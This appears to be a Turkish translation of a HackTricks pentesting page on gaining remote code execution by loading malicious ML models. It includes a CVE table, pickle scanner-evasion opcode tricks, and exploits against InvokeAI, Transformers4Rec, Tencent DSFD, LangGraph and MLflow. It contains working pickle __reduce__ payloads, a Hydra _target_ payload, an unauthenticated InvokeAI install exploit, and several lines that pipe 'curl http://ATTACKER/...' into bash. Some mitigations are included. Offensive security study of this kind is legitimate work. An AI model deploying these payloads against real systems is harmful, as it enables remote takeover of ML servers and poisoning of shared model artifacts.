# <span class="translation-source-anchor" id="models-rce"></span>Modellerden RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Modellerin RCE'ye yol açması

Makine öğrenimi modelleri genellikle ONNX, TensorFlow, PyTorch vb. gibi farklı biçimlerde paylaşılır. Bu modeller, kullanılmak üzere geliştiricilerin makinelerine veya üretim sistemlerine yüklenebilir. Modellerin genellikle kötü amaçlı kod içermemesi gerekir; ancak modelin, tasarlanan bir özellik olarak veya model yükleme kitaplığındaki bir güvenlik açığı nedeniyle sistemde rastgele kod yürütmek için kullanılabildiği bazı durumlar vardır.

Aşağıdaki tabloda bu kategorideki temsilî güvenlik açıkları listelenmiştir:

| **Çerçeve / Araç**        | **Güvenlik Açığı (varsa CVE)**                                                    | **RCE Vektörü**                                                                                                                           | **Kaynaklar**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Şu öğede güvenli olmayan serileştirme çözme:* `torch.load` **(CVE-2025-32434)**                                                              | Model denetim noktasındaki kötü amaçlı pickle, kod yürütülmesine yol açar (`weights_only` korumasını atlayarak)                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF + kötü amaçlı model indirme kod yürütülmesine yol açar; yönetim API'sinde Java serileştirme çözme yoluyla RCE                                        | |
| **NVIDIA Merlin Transformers4Rec** | `torch.load` aracılığıyla güvenli olmayan denetim noktası serileştirme çözme **(CVE-2025-23298)**                                           | Güvenilmeyen denetim noktası, `load_model_trainer_states_from_checkpoint` sırasında pickle azaltıcısını tetikleyerek ML çalışanında kod yürütülmesine yol açar            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (SQLite/Redis denetim noktası işaretçileri) | SQL enjeksiyonu + güvenli olmayan MessagePack uzantı kancası **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | Kullanıcı denetimindeki `filter` anahtarı, SQL/JSON yolu söz dizimi enjekte eder; `UNION SELECT` sahte bir denetim noktası satırı oluşturur, ardından `msgpack` serileştirme çözme işlemi saldırganın seçtiği Python kodunu içe aktarır ve çağırır | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (güvenli olmayan YAML) <br> **CVE-2024-3660** (Keras Lambda)                                                      | YAML'den model yüklemek `yaml.unsafe_load` kullanır (kod çalıştırma) <br> **Lambda** katmanıyla model yüklemek rastgele Python kodu çalıştırır          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (TFLite ayrıştırması)                                                                                          | Özel hazırlanmış `.tflite` modeli tamsayı taşmasına ve ardından yığın bozulmasına yol açar (olası uzaktan kod yürütme)                                                      | |
| **Scikit-learn** (Python)   | **CVE-2020-13092** (joblib/pickle)                                                                                           | `joblib.load` aracılığıyla model yüklemek, saldırganın `__reduce__` yükünü içeren pickle'ı çalıştırır                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (güvenli olmayan `np.load`) *itirazlı*                                                                              | `numpy.load` varsayılan olarak pickle'lanmış nesne dizilerine izin veriyordu; kötü amaçlı `.npy/.npz` dosyası kod çalıştırır                                            | |
| **ONNX / ONNX Runtime**     | **CVE-2022-25882** (dizin geçişi) <br> **CVE-2024-5187** (tar geçişi)                                                    | ONNX modelinin harici ağırlık yolu dizin dışına çıkabilir (rastgele dosyaları okur) <br> Kötü amaçlı bir ONNX model tar arşivi rastgele dosyaların üzerine yazabilir (uzaktan kod yürütmeye yol açar) | |
| ONNX Runtime (tasarım riski)  | *(CVE yok)* ONNX özel işlemleri / kontrol akışı                                                                                    | Özel operatörlü bir model, saldırganın yerel kodunun yüklenmesini gerektirir; karmaşık model grafikleri mantığın kötüye kullanılmasıyla istenmeyen hesaplamaları çalıştırabilir   | |
| **NVIDIA Triton Server**    | **CVE-2023-31036** (yol geçişi)                                                                                          | `--model-control` etkinken model yükleme API'sini kullanmak, göreli yol geçişiyle dosya yazılmasına olanak tanır (ör. uzaktan kod yürütme için `.bashrc` dosyasının üzerine yazma)    | |
| **GGML (GGUF biçimi)**      | **CVE-2024-25664 … 25668** (birden çok yığın taşması)                                                                         | Bozuk bir GGUF model dosyası, ayrıştırıcıda yığın arabellek taşmalarına neden olur ve kurbanın sisteminde rastgele kod yürütülmesini mümkün kılar                     | |
| **Keras (eski biçimler)**   | *(Yeni CVE yok)* Eski Keras H5 modeli                                                                                         | Lambda katmanı kodu içeren kötü amaçlı HDF5 (`.h5`) modeli, yükleme sırasında yine kod çalıştırır (Keras safe_mode eski biçimi kapsamıyor – “sürüm düşürme saldırısı”) | |
| **Diğerleri** (genel)        | *Tasarım kusuru* – Pickle serileştirmesi                                                                                         | Birçok ML aracı (ör. pickle tabanlı model biçimleri, Python `pickle.load`), önlem alınmadığı sürece model dosyalarına gömülü rastgele kodu çalıştırır | |
| **NeMo / uni2TS / FlexTok (Hydra)** | `hydra.utils.instantiate()` işlevine aktarılan güvenilmeyen meta veriler **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Saldırganın denetimindeki model meta verileri/yapılandırması, `_target_` değerini rastgele bir çağrılabilir nesneye (ör. `builtins.exec`) ayarlar → “güvenli” biçimlerde bile (`.safetensors`, `.nemo`, depo `config.json`) yükleme sırasında çalıştırılır | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Ayrıca, [PyTorch](https://github.com/pytorch/pytorch/security) tarafından kullanılanlar gibi, sistemde rastgele kod çalıştırmak için kullanılabilecek pickle tabanlı bazı Python modelleri de vardır; bunun için `weights_only=True` olmadan yüklenmeleri gerekir. Bu nedenle, yukarıdaki tabloda listelenmemiş olsalar bile, pickle tabanlı her model bu tür saldırılara özellikle açık olabilir.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Pickle tabanlı kontrol noktalarında statik denetimleri atlatma

Kısıtlamasız `pickle.load()`, `joblib.load()` veya `torch.load(..., weights_only=False)` çağıran bir model yükleme yolu, yalnızca bir ayrıştırıcı değil, kod yürütme noktasıdır.<sup>[[22]](#references)</sup> PyTorch 2.6'da Özel bir pickle modülü sağlanmadığında `torch.load()` varsayılan olarak `weights_only=True` değerini kullanır; aşağıdaki örneklerde desteklenmeyen bir nesnenin yüklenebilmesi için kısıtlamasız bir yükleyici veya bu korumayı devre dışı bırakan bir uygulama gerekir.<sup>[[4]](#references)</sup> Temiz bir statik tarama sonucu bu sınırı değiştirmez.<sup>[[21]](#references)</sup>

Temel `__reduce__` ilkesi için [Python pickle serileştirmesini açma](../pentesting-web/deserialization/#pickle) bölümüne, çalışma zamanı içe aktarma denetimleri için [Fickling'in ML içe aktarma izin listesi](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) bölümüne bakın.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Çağrılabilir bir nesne kaydedin, ardından `EXT2` ile çözümleyin

Bir pickle, `REDUCE` aracılığıyla `copyreg.add_extension` işlevini çağırarak bir modül/ad çiftini saldırganın seçtiği sayısal bir uzantı koduna kaydedebilir. Daha sonra `EXT2`, bu kodu çağrılabilir nesneye çözümler; başka bir `REDUCE` de bu nesneyi çağırabilir. Dolayısıyla kritik çağrılabilir nesne, `GLOBAL` veya `STACK_GLOBAL` işlem kodunun işlenen değeri değildir. Binarly bunu `multiprocessing.util.spawnv_passfds` ile gösterdi; değerlendirilen beş tarayıcıdan dördü bunu gözden kaçırırken SaferPickle algıladı. Kayıt defteri değişikliği ve `EXT2` çözümlemesi aynı pickle açma işlemi içinde gerçekleşir.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Bu, tam bir kontrol noktası değil, işlem kodlarının taslağıdır: dış yükleyici çevreleyen pickle akışını kabul etmelidir. Yalnızca tehlikeli çağrılabilir nesneler için `GLOBAL` işlenenlerini arayan bir tarayıcı, sonraki aramayı gözden kaçırır; `EXT2` desteği olmayan bir tarayıcı ise hüküm vermeden önce başarısız olabilir. Katı bir izin listesi `copyreg.add_extension` öğesini de reddedebilir.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Oluşturulan kod nesnesi türlerini sıradan işlevlerin arkasına gizleyin

Başka bir pickle zinciri, `type(copy.copy)` üzerinden `FunctionType` ve `type(copy.copy.__code__)` üzerinden `CodeType` elde edebilir; ardından sağlanan bayt kodundan bir kod nesnesi oluşturup bunu bir işlev olarak sarabilir ve çağırabilir. Yayımlanan varyant, `operator.methodcaller('__getattribute__', '__code__')` aracılığıyla `__code__` değerini elde eder; böylece pickle'ın bu kuruculardan herhangi birini adıyla içe aktarması gerekmez. `CodeType(...)` alan düzeni ve bayt kodu, CPython sürümüne özeldir; farklı bir yorumlayıcı için oluşturulmuş bir yük, çalıştırılmadan önce başarısız olabilir. SaferPickle gösterilen örneği yine de işaretledi, ancak bunu `suspicious` düzeyine indirdi; değerlendirilen diğer dört tarayıcı bunu gözden kaçırdı.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Bir pickle bağımsız değişkeninden ikinci bir model yüklemesini tetikleyin

Dıştaki bir pickle, saldırganın sağladığı serileştirilmiş modeli bağımsız değişken olarak `torch.storage._load_from_bytes` işlevine iletebilir. Bu işlev `torch.load(io.BytesIO(b), weights_only=False)` çağrısını yapar; dolayısıyla iç içe geçmiş model, üst düzey bir işlem kodu tarayıcısına yalnızca tek bir çağrılabilir nesneye aktarılan baytlar gibi görünse de, yalnızca ağırlıkları yükleme kısıtlaması olmadan seri durumdan çıkarılır. Dış yüklemenin yine de bu çağrılabilir nesneye izin vermesi gerekir; `weights_only=True`, dıştaki pickle'ın bunu kabul etmesini kendiliğinden sağlamaz. İç içe geçmiş baytları özyinelemeli olarak incelemeyen tarayıcılar, içteki `GLOBAL`/`REDUCE` zincirini gözden kaçırabilir.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Eski bir pickle modülü adını yükleme sırasında çözümleyin

3'ün altındaki pickle protokollerinde Python'ın varsayılan `fix_imports=True` ayarı, bir `GLOBAL` başvurusunu `commands.run` üzerinden `_compat_pickle.IMPORT_MAPPING` aracılığıyla `subprocess.run` öğesine eşler. Bu nedenle, gerçek modül dizgesini `subprocess` kara listesiyle karşılaştıran bir tarayıcı, çalışma zamanında kullanılan çağrılabilir nesneyi gözden kaçırabilir. Bunun için uyumluluk eşlemesini koruyan ve ortaya çıkan çağrı bağımsız değişkenlerini kabul eden bir yükleyici gerekir.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>ZIP olmayan bir kontrol noktasını yalnızca ZIP tarayan bir tarayıcıdan geçirin

Biçim seçimi, işlem kodu incelemesinden bağımsız olarak başarısız olabilir: Binarly, ModelScan 0.8.8'in `.bin`, `.pt`, `.pth` ve `.ckpt` dosyalarını ZIP'e özgü bir PyTorch tarayıcısına yönlendirdiğini ve ZIP olmayan bir pickle akışını düz pickle tarayıcısına geri dönmek yerine atladığını tespit etti. Ayrıca, `torch.load()` tarafından kabul edilen ancak ModelScan ve JFrog'un incelemediği eski bir TAR model düzenini de belgeledi. Bunlar belirli tarayıcı sürümlerindeki eksikliklerdir; her model tarayıcısının özelliği değildir.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Statik ayrıştırıcı bozuk sona ulaşmadan önce kod çalıştırın

Bir pickle'ı `pickletools.genops()` ile baştan sona gezen bir tarayıcı, geçerli bir `REDUCE` işleminden sonraki kesik bir işlem kodunda hata verebilir. Kısıtlanmamış unpickler, yüklemenin tamamı daha sonra bir istisnayla sonuçlansa bile, bu sona ulaşmadan önce çağrılabilir nesneyi zaten çağırmış olur. Bildirilen örnekte, çalıştıran `REDUCE` işlem kodunun hemen arkasına kesik bir `BINUNICODE` yerleştirilmişti; bunun sonucunda, daha önce dosyaya yazma yan etkisi gerçekleşmiş olmasına rağmen `pickletools.genops()` başarısız oldu. Bu, yalnızca tarayıcı ayrıştırma hatasını temiz kabul ederse veya dosyayı atlarsa tarayıcıyı atlatır. Yalnızca yan etki, başarıyla döndürülmüş bir model olmadan da önemliyse işe yarar; yüklemenin tamamlanmasını gerektiren bir hedef bu yapıyı reddedebilir.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Hydra meta verileri → RCE (safetensors ile bile çalışır)

`hydra.utils.instantiate()`, yapılandırma/meta veri nesnesindeki noktalı herhangi bir `_target_` öğesini içe aktarır ve çağırır. Hugging Face Transformers gibi kütüphaneler **güvenilmeyen model meta verilerini** `instantiate()` işlevine verdiğinde, saldırgan, model yüklenirken hemen çalıştırılacak bir çağrılabilir öğe ve bağımsız değişkenler sağlayabilir (pickle gerekmez).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Yük örneği (`.nemo` içindeki `model_config.yaml`, depodaki `config.json` veya `.safetensors` içindeki `__metadata__` ile çalışır):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Önemli noktalar:
- NeMo `restore_from/from_pretrained`, uni2TS Hugging Face kodlayıcıları ve FlexTok yükleyicilerinde model başlatılmadan önce tetiklenir.
- Hydra’nın dizge engelleme listesi, alternatif içe aktarma yollarıyla (ör. `enum.bltns.eval`) veya uygulamanın çözdüğü adlarla (ör. `nemo.core.classes.common.os.system` → `posix`) aşılabilir.<sup>[[14]](#references)</sup>
- FlexTok ayrıca dizgeye dönüştürülmüş meta verileri `ast.literal_eval` ile ayrıştırır; bu da Hydra çağrısından önce hizmet reddine (CPU/bellek tüketiminin aşırı artmasına) yol açabilir.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 `torch.load` üzerinden InvokeAI RCE (CVE-2024-12029)

`InvokeAI`, Stable Diffusion için popüler bir açık kaynaklı web arayüzüdür. **5.3.1 – 5.4.2** sürümleri, kullanıcıların rastgele URL’lerden model indirip yüklemesine olanak tanıyan `/api/v2/models/install` REST uç noktasını sunar.<sup>[[1]](#references)</sup>

Uç nokta, dahili olarak en sonunda şunu çağırır:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Sağlanan dosya bir **PyTorch kontrol noktası (`*.ckpt`)** olduğunda, `torch.load` bir **pickle serileştirmesini çözer**.  İçerik doğrudan kullanıcının denetimindeki URL’den geldiği için saldırgan, kontrol noktası dosyasına özel bir `__reduce__` yöntemi olan kötü amaçlı bir nesne yerleştirebilir; bu yöntem **serileştirme çözülürken** çalıştırılır ve InvokeAI sunucusunda **uzaktan kod yürütülmesine (RCE)** yol açar.

Güvenlik açığına **CVE-2024-12029** kimliği atanmıştır (CVSS 9.8, EPSS %61.17).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Saldırının adım adım gösterimi

1. Kötü amaçlı bir kontrol noktası oluşturun:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. `payload.ckpt` dosyasını denetiminizdeki bir HTTP sunucusunda barındırın (ör. `http://ATTACKER/payload.ckpt`).
3. Güvenlik açığı bulunan uç noktayı tetikleyin (kimlik doğrulama gerekmez):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. InvokeAI dosyayı indirdiğinde `torch.load()` çağrılır → `os.system` aracı çalışır ve saldırgan, InvokeAI sürecinin bağlamında kod yürütme olanağı elde eder.

Hazır istismar: **Metasploit** modülü `exploit/linux/http/invokeai_rce_cve_2024_12029` tüm akışı otomatikleştirir.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Koşullar

•  InvokeAI 5.3.1-5.4.2 (tarama bayrağı varsayılanı **false**)
•  `/api/v2/models/install` saldırgan tarafından erişilebilir
•  Sürecin kabuk komutlarını çalıştırma izinleri var

#### <span class="translation-source-anchor" id="mitigations"></span>Azaltıcı önlemler

* **InvokeAI ≥ 5.4.3** sürümüne yükseltin – yama, varsayılan olarak `scan=True` ayarını yapar ve serileştirme çözülmeden önce kötü amaçlı yazılım taraması gerçekleştirir.<sup>[[2]](#references)</sup>
* Tensör durum sözlükleri için belgelenmiş `torch.load(file, weights_only=True)` API’sini kullanın.<sup>[[26]](#references)</sup> Bu, unpickling işlemini kısıtlar ancak hizmet reddi saldırılarını önlemez.<sup>[[4]](#references)</sup>
* Model kaynakları için izin listeleri / imzalar uygulayın ve hizmeti en az ayrıcalık ilkesiyle çalıştırın.

> ⚠️ **Herhangi** bir Python pickle tabanlı biçimin (birçok `.pt`, `.pkl`, `.ckpt`, `.pth` dosyası dahil) güvenilmeyen kaynaklardan serileştirme çözümlemesinin doğası gereği güvenli olmadığını unutmayın.

---

Ters proxy arkasındaki eski InvokeAI sürümlerinde bu kuralları mevcut model yükleme proxy konumuna ekleyin. Nginx ilk eşleşen kuralda durur; bu nedenle CI izin listesi `deny all` kuralından önce gelmelidir; sıralamayı tersine çevirmek CI istemcilerini de engeller.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 Güvenli olmayan `torch.load` nedeniyle NVIDIA Merlin Transformers4Rec RCE (CVE-2025-23298)

NVIDIA’nın Transformers4Rec’i (Merlin’in bir parçası), kullanıcı tarafından sağlanan yollar üzerinde doğrudan `torch.load()` çağıran güvenli olmayan bir denetim noktası yükleyicisini açığa çıkardı. `torch.load`, Python `pickle` kullandığından saldırganın kontrolündeki bir denetim noktası, serileştirme çözümlemesi sırasında bir reducer aracılığıyla rastgele kod çalıştırabilir.<sup>[[5]](#references)</sup>

Güvenlik açığı içeren yol (düzeltme öncesi): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Bu neden RCE’ye yol açar: Python pickle’da bir nesne, çağrılabilir bir nesne ile argümanları döndüren bir reducer (`__reduce__`/`__setstate__`) tanımlayabilir. Çağrılabilir nesne, pickle çözümlemesi sırasında çalıştırılır. Böyle bir nesne bir denetim noktasında bulunuyorsa, herhangi bir ağırlık kullanılmadan önce çalışır.

En küçük kötü amaçlı denetim noktası örneği:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Dağıtım vektörleri ve etki alanı:
- Depolar, depolama alanları veya yapıt kayıtları aracılığıyla paylaşılan Truva atı eklenmiş denetim noktaları/modeller
- Denetim noktalarını otomatik yükleyen otomatik devam ettirme/dağıtım işlem hatları
- Kod, eğitim/çıkarım çalışanlarının içinde, çoğu zaman yükseltilmiş ayrıcalıklarla (ör. kapsayıcılarda root olarak) çalıştırılır

Düzeltme: [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) commit’i (PR #802), doğrudan `torch.load()` çağrısını `transformers4rec/utils/serialization.py` içinde uygulanan, kısıtlı ve izin listesine dayalı bir serileştirme çözümleyicisiyle değiştirdi. Yeni yükleyici türleri/alanları doğrular ve yükleme sırasında rastgele çağrılabilir nesnelerin çalıştırılmasını önler.<sup>[[7]](#references)</sup>

PyTorch denetim noktalarına yönelik savunma önerileri:
- Güvenilmeyen verilerin pickle çözümlemesini yapmayın. Mümkün olduğunda [Safetensors](https://huggingface.co/docs/safetensors/index) veya ONNX gibi çalıştırılabilir olmayan biçimleri tercih edin.
- PyTorch serileştirmesini kullanmanız gerekiyorsa `weights_only=True` olduğundan emin olun (daha yeni PyTorch sürümlerinde desteklenir) veya Transformers4Rec yamasına benzer, izin listesi kullanan özel bir pickle çözümleyici kullanın.<sup>[[4]](#references)</sup>
- Model kökeni/imzalarını doğrulayın ve serileştirme çözümlemesini korumalı alana alın (seccomp/AppArmor; root olmayan kullanıcı; kısıtlı dosya sistemi ve dış ağa çıkış yok).
- Denetim noktası yükleme sırasında ML hizmetlerinden beklenmeyen alt süreçler başlatılıp başlatılmadığını izleyin; `torch.load()`/`pickle` kullanımını takip edin.

Kavram kanıtı ve güvenlik açığı/yama referansları:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Yama öncesi savunmasız yükleyici: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- Kötü amaçlı checkpoint POC: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Yama sonrası yükleyici: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Örnek – kötü amaçlı bir PyTorch modeli oluşturma

- Modeli oluşturun:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Modeli yükleyin:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Serileştirme dışı bırakma Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

Tencent’in FaceDetection-DSFD’si, kullanıcı denetimindeki verileri serileştirmeden çıkaran bir `resnet` uç noktası sunar. ZDI, uzaktaki bir saldırganın kurbanı kötü amaçlı bir sayfayı/dosyayı yüklemeye zorlayabildiğini, bu sayfanın/dosyanın hazırlanmış bir serileştirilmiş blob’u söz konusu uç noktaya göndermesini sağlayabildiğini ve `root` olarak serileştirmeden çıkarma işlemini tetikleyerek sistemin tamamen ele geçirilmesine yol açabildiğini doğruladı.

İstismar akışı, tipik pickle kötüye kullanımlarını izler:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Serileştirmeden çıkarma sırasında erişilebilen herhangi bir gadget (oluşturucular, `__setstate__`, çerçeve geri çağrıları vb.), taşımanın HTTP, WebSocket veya izlenen bir dizine bırakılan bir dosya olmasından bağımsız olarak aynı şekilde silah olarak kullanılabilir.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>LangGraph denetim noktası SQLi → MessagePack RCE

Bu saldırı zinciri ilginçtir; çünkü saldırganın **kötü amaçlı bir model dosyası yüklemesi gerekmez**. Bunun yerine uygulama, bir **AI aracısı kalıcılık API’si** (`get_state_history(..., filter=...)`) sunar ve kullanıcı girdisi checkpointer sorgu oluşturucusuna ulaşır.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. Meta veri filtrelerinde yapısal SQLi

Savunmasız bir SQLite kalıbı şöyleydi:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Değer daha sonra bağlanır, ancak `query_key`, **JSON yolu dizesine** birleştirilir; bu nedenle sözlük anahtarındaki bir `'`, `'$.{query_key}'` ifadesinden çıkarak SQL enjeksiyonu yapar. Aynı ders **JSON yolları, tanımlayıcılar, işleçler, `LIMIT` ve TTL alanları** için de geçerlidir: yer tutucular yalnızca değerleri korur, sorgunun yapısal sözdizimini değil.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` yalnızca veri hırsızlığını değil, sonraki aşamalardaki hedefleri de hedefleyebilir

Sorgu, daha sonra şu şekilde kullanılan `type` ve serileştirilmiş `checkpoint` baytlarını döndürür:

```python
self.serde.loads_typed((type, checkpoint))
```

Bu, `WHERE` yan tümcesindeki bir SQLi’nin **sahte bir sonuç satırı** ekleyebileceği anlamına gelir:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Daha sonraki kod seçilen herhangi bir sütunu ayrıştırıyor, serileştirmeden çıkarıyor, yazıyor veya çalıştırıyorsa, bu sütunları ilgili hedefleriyle eşleştirin. Bu durumda sahte satır, SQLi’yi **saldırganın denetimindeki serileştirmeden çıkarma işlemine** dönüştürür.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Güvensiz MessagePack uzantı kancaları, kod gadget’larıyla eşdeğerdir

LangGraph’ın `msgpack` yolu, iç içe bir demeti açıp şunu çalıştıran özel bir uzantı kancası kullanıyordu:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Dolayısıyla `("os", "system", "id > /tmp/pwned")` benzeri bir şeyi kodlayan bir MessagePack uzantı nesnesi, `os` modülünü içe aktarır, `system` işlevini çözümler ve komutu çalıştırır. AI çerçevelerini incelerken dinamik içe aktarımlar, yansıma veya rastgele çağrılabilir dağıtımı için **özel MessagePack/JSON/pickle geri yükleyicilerini** denetleyin.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Aracı çerçeveleri için pratik denetim yöntemi

Şu noktalara ulaşan kullanıcı denetimindeki tüm girdileri gözden geçirin:
- durum geçmişi / bellek / yeniden oynatma / kontrol noktası listeleme API'leri
- SQL veya Redis sorgu parçaları oluşturan yapılandırılmış filtre oluşturucular
- özel serileştirme çözücüleri (`pickle`, `msgpack`, `json` nesne kancaları, YAML kurucuları)
- kalıcılık katmanından döndürülen satırlara güvenen kurtarma yolları

Bu özel zincir, güvenilmeyen kullanıcıların `filter` değerini denetleyebildiği durumlarda **SQLite** veya **Redis** kontrol noktası tutucuları kullanan, kendi sunucularında barındırılan LangGraph dağıtımlarını etkiledi. Açıklamada belirtilen yamalı sürümler: `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` ve `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>MLflow PyFunc yapıtının üzerine yazarak pickle RCE

`PythonModel` öğesinden oluşturulan bir MLflow PyFunc, serileştirilmiş nesneyi `python_model.pkl` olarak depolayabilir. Model meta verileri, yükleyicisi olarak `mlflow.pyfunc.model` öğesini belirtir ve MLflow'un uygulaması, kaydedilen Python modeli için bu dosya adını kullanır. Bunun sonucunda, yapıt deposuna yazma erişimi, modeli daha sonra yükleyen başka bir uygulamada kod yürütülmesine yol açabilir.<sup>[[17]](#references)[[18]](#references)</sup>

İşe yarayan zincir şudur: **yapıt yazma izni → pickle dosyasını değiştirme → çıkarım tüketicisinin dosyayı yeniden yüklemesini sağlama**. Proxy üzerinden sunulan `mlflow-artifacts:/...` kök dizinini kullanan bir deneme için denemenin, çalıştırmanın ve model yapıtının yolunu belirleyin. İzleme sunucusu, `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>` üzerinde `GET` ve `PUT` sunar.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

